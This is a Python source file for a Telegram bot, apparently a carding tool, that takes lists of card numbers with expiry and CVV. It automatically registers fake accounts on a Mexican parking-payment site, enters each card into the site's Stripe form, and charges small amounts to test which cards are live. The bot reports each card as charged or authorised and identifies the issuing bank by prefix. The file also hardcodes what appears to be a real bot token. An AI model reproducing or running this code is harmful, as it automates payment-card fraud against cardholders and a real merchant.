import logging
import os
import random
import re
import string
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import telebot
from playwright.sync_api import sync_playwright

BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()
DOMAIN = "https://park.inde.com.mx"
MAX_WORKERS = 1
MAX_CONCURRENT_BROWSERS = 1

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"
    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]
    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"
    return "BANCO NO IDENTIFICADO 🇲🇽"


class ParkINDEPlaywrightRunner:
    def __init__(self, max_browsers=MAX_CONCURRENT_BROWSERS):
        self._sem = threading.Semaphore(max_browsers)

    def _gen_cuenta(self):
        sufijo = "".join(
            random.choice(string.ascii_lowercase + string.digits)
            for _ in range(9)
        )
        return {
            "name": f"Usuario {random.randint(1000, 9999)}",
            "email": f"user_{sufijo}@gmail.com",
            "password": f"Pass#{random.randint(1000, 9999)}aB",
        }

    def _rellenar_stripe_elements(self, page, carta, mes, ano, cvv, holder_name):
        num_limpio = re.sub(r"\D", "", str(carta or ""))
        mes_2d = str(mes or "").strip().zfill(2)[:2]
        ano_str = str(ano or "").strip()
        ano_2d = ano_str[-2:].zfill(2)
        exp_combinado = f"{mes_2d}{ano_2d}"
        cvc_limpio = str(cvv or "").strip()

        # Campos fuera del iframe de Stripe (si existen en la vista)
        for sel in (
            "input[name='name']",
            "input[name='holder_name']",
            "input[name='cardholder']",
            "input[autocomplete='cc-name']",
        ):
            loc = page.locator(sel)
            if loc.count() > 0 and loc.first.is_visible():
                loc.first.fill(holder_name)
                break

        # Intentar rellenar dentro de los frames de Stripe Elements
        frames = [
            f for f in page.frames if "stripe.com" in (f.url or "").lower()
        ]
        for frame in frames:
            for sel in (
                "input[name='number']",
                "input[name='cardnumber']",
                "input[autocomplete='cc-number']",
            ):
                loc = frame.locator(sel)
                if loc.count() > 0:
                    loc.first.click()
                    loc.first.type(num_limpio, delay=25)
                    break

            for sel in (
                "input[name='expiry']",
                "input[name='exp-date']",
                "input[autocomplete='cc-exp']",
            ):
                loc = frame.locator(sel)
                if loc.count() > 0:
                    loc.first.click()
                    loc.first.type(exp_combinado, delay=25)
                    break

            for sel in (
                "input[name='cvc']",
                "input[name='cvv']",
                "input[autocomplete='cc-csc']",
            ):
                loc = frame.locator(sel)
                if loc.count() > 0:
                    loc.first.click()
                    loc.first.type(cvc_limpio, delay=25)
                    break

    def procesar_tarjeta(self, carta, mes, ano, cvv, importe=50, modo="charge"):
        banco = detectar_banco_por_bin(carta)
        monto_objetivo = int(importe) if importe is not None else 50
        ini = time.time()

        with self._sem:
            browser = None
            context = None
            try:
                with sync_playwright() as p:
                    browser = p.chromium.launch(
                        headless=True,
                        args=[
                            "--no-sandbox",
                            "--disable-dev-shm-usage",
                            "--disable-gpu",
                        ],
                    )
                    context = browser.new_context(
                        viewport={"width": 1280, "height": 800}
                    )
                    page = context.new_page()
                    page.set_default_timeout(20000)

                    cuenta = self._gen_cuenta()

                    # 1. Registro de cuenta nueva
                    page.goto(
                        f"{DOMAIN}/register", wait_until="domcontentloaded"
                    )
                    page.locator(
                        "input[name='name'], input[type='text']"
                    ).first.fill(cuenta["name"])
                    page.locator(
                        "input[name='email'], input[type='email']"
                    ).first.fill(cuenta["email"])

                    pass_locs = page.locator("input[type='password']")
                    if pass_locs.count() > 0:
                        pass_locs.nth(0).fill(cuenta["password"])
                    if pass_locs.count() > 1:
                        pass_locs.nth(1).fill(cuenta["password"])

                    checkboxes = page.locator("input[type='checkbox']")
                    for i in range(checkboxes.count()):
                        cb = checkboxes.nth(i)
                        if not cb.is_checked():
                            cb.check(force=True)

                    page.locator("button[type='submit']").first.click()
                    page.wait_for_timeout(2000)

                    # 2. Ir a /payment-method/create y rellenar Stripe Elements
                    page.goto(
                        f"{DOMAIN}/payment-method/create",
                        wait_until="networkidle",
                    )
                    page.wait_for_timeout(1500)

                    self._rellenar_stripe_elements(
                        page, carta, mes, ano, cvv, cuenta["name"]
                    )
                    page.wait_for_timeout(1000)

                    submit_pm = page.locator("button[type='submit']")
                    if submit_pm.count() > 0:
                        submit_pm.first.click()
                        page.wait_for_timeout(2500)

                    cuerpo_asoc = page.inner_text("body")
                    bajo_asoc = cuerpo_asoc.lower()

                    if (
                        "error" in bajo_asoc
                        or "declin" in bajo_asoc
                        or "invalid" in bajo_asoc
                    ):
                        return {
                            "estado_oper": "failed",
                            "mensaje_servicio": re.sub(
                                r"\s+", " ", cuerpo_asoc
                            ).strip()[:150]
                            or "Rechazado al asociar tarjeta.",
                            "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                            "monto": monto_objetivo,
                            "modo": modo,
                            "banco": banco,
                        }

                    if modo == "auth" or monto_objetivo == 0:
                        return {
                            "estado_oper": "auth_live",
                            "mensaje_servicio": "Flujo AUTH ejecutado en /payment-method/create.",
                            "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                            "monto": monto_objetivo,
                            "modo": modo,
                            "banco": banco,
                        }

                    # 3. Ir a /balance y ejecutar recarga
                    page.goto(f"{DOMAIN}/balance", wait_until="networkidle")
                    page.wait_for_timeout(1200)

                    amount_input = page.locator(
                        "input[name='amount'], input[type='number']"
                    )
                    if amount_input.count() > 0:
                        amount_input.first.fill(str(monto_objetivo))

                    submit_bal = page.locator("button[type='submit']")
                    if submit_bal.count() > 0:
                        submit_bal.first.click()
                        page.wait_for_timeout(2500)

                    cuerpo_bal = page.inner_text("body")
                    bajo_bal = cuerpo_bal.lower()

                    if (
                        "exitos" in bajo_bal
                        or "confirma" in bajo_bal
                        or "success" in bajo_bal
                        or "aprob" in bajo_bal
                    ):
                        estado_final = "charged_live"
                        msg_final = "Pago confirmado por sistema."
                    else:
                        estado_final = "auth_live"
                        msg_final = (
                            re.sub(r"\s+", " ", cuerpo_bal).strip()[:140]
                            or "Revisar respuesta en /balance."
                        )

                    return {
                        "estado_oper": estado_final,
                        "mensaje_servicio": msg_final,
                        "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                        "monto": monto_objetivo,
                        "modo": modo,
                        "banco": banco,
                    }

            except Exception as ex:
                logger.exception("Error en flujo Playwright")
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": str(ex)[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": monto_objetivo,
                    "modo": modo,
                    "banco": banco,
                }
            finally:
                for obj in (context, browser):
                    if obj is not None:
                        try:
                            obj.close()
                        except Exception:
                            pass

    def proc_arch(self, txt_cuerpo_raw, amount, modo="charge"):
        respuestas = []
        lineas = [
            l.strip() for l in (txt_cuerpo_raw or "").splitlines() if l.strip()
        ]
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
            futuros = {}
            for linea in lineas:
                partes = linea.split("|") if "|" in linea else linea.split(",")
                if len(partes) < 4:
                    continue
                num, mes, ano, cvc = [p.strip() for p in partes[:4]]
                fut = pool.submit(
                    self.procesar_tarjeta, num, mes, ano, cvc, amount, modo
                )
                futuros[fut] = linea
            for fut in as_completed(futuros):
                res = fut.result()
                res["origLine"] = futuros[fut]
                respuestas.append(res)
        return respuestas


user_selected_action = {}
runner = ParkINDEPlaywrightRunner(max_browsers=MAX_CONCURRENT_BROWSERS)
app_telebot = telebot.TeleBot(BOT_TOKEN)


def construir_salida_grafica(detalles, etiqueta_origen):
    modo = detalles.get("modo", "charge")
    estado = detalles.get("estado_oper", "failed")
    emoji = (
        "🟢"
        if estado == "charged_live"
        else ("🟡" if estado == "auth_live" else "🔴")
    )
    status_text = (
        "LIVE CHARGED"
        if estado == "charged_live"
        else (
            "LIVE AUTH / FONDOS"
            if estado == "auth_live"
            else ("AUTH FAILED" if modo == "auth" else "CHARGED FAILED")
        )
    )
    importe_txt = (
        "AUTH (sin cargo)"
        if modo == "auth"
        else f"${detalles.get('monto', 0)} MXN"
    )
    banco = detalles.get("banco") or detectar_banco_por_bin(etiqueta_origen)
    msg = str(detalles.get("mensaje_servicio", "")).replace('"', "")
    tiempo = detalles.get("tiempo_real_duran", "00.00")

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: {importe_txt}
🏦 Banco: {banco}
🌐 Gateway: INDE
⏰ Tiempo: {tiempo} s
📡 Estado: {estado.upper()}
📇 Respuesta: {msg}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludar_inicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    markup.add(
        telebot.types.KeyboardButton("🔑 AUTH (Asociar)"),
        telebot.types.KeyboardButton("💰 $20 MXN"),
        telebot.types.KeyboardButton("💰 $50 MXN"),
        telebot.types.KeyboardButton("💰 $100 MXN"),
        telebot.types.KeyboardButton("💰 $200 MXN"),
    )
    app_telebot.reply_to(message, "Selecciona una opción:", reply_markup=markup)


@app_telebot.message_handler(
    func=lambda m: m.text
    in [
        "🔑 AUTH (Asociar)",
        "💰 $20 MXN",
        "💰 $50 MXN",
        "💰 $100 MXN",
        "💰 $200 MXN",
    ]
)
def manejar_botones(message):
    mapa = {
        "🔑 AUTH (Asociar)": ("auth", 0),
        "💰 $20 MXN": ("charge", 20),
        "💰 $50 MXN": ("charge", 50),
        "💰 $100 MXN": ("charge", 100),
        "💰 $200 MXN": ("charge", 200),
    }
    modo, monto = mapa[message.text]
    user_selected_action[message.chat.id] = (modo, monto)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o el texto con las tarjetas para {'asociar (AUTH sin cargo)' if modo == 'auth' else f'cargar ${monto} MXN'}.",
    )


def ejecutar_lote(message, contenido, modo, monto):
    lineas = [l for l in (contenido or "").splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(lineas)} tarjetas (Playwright · 1 worker)... ⏳",
    )
    resultados = runner.proc_arch(contenido, monto, modo=modo)
    for res in resultados:
        app_telebot.send_message(
            message.chat.id,
            construir_salida_grafica(res, res.get("origLine", "")),
        )


@app_telebot.message_handler(func=lambda m: m.document is not None)
def manejar_doc(message):
    info = app_telebot.get_file(message.document.file_id)
    data = app_telebot.download_file(info.file_path)
    contenido = data.decode("utf-8", errors="ignore")
    modo, monto = user_selected_action.pop(message.chat.id, ("charge", 50))
    ejecutar_lote(message, contenido, modo, monto)


@app_telebot.message_handler(func=lambda m: bool(m.text))
def manejar_texto(message):
    if message.chat.id not in user_selected_action:
        return
    modo, monto = user_selected_action.pop(message.chat.id)
    ejecutar_lote(message, message.text, modo, monto)


if __name__ == "__main__":
    app_telebot.remove_webhook()
    app_telebot.polling(none_stop=True, interval=0, timeout=20)
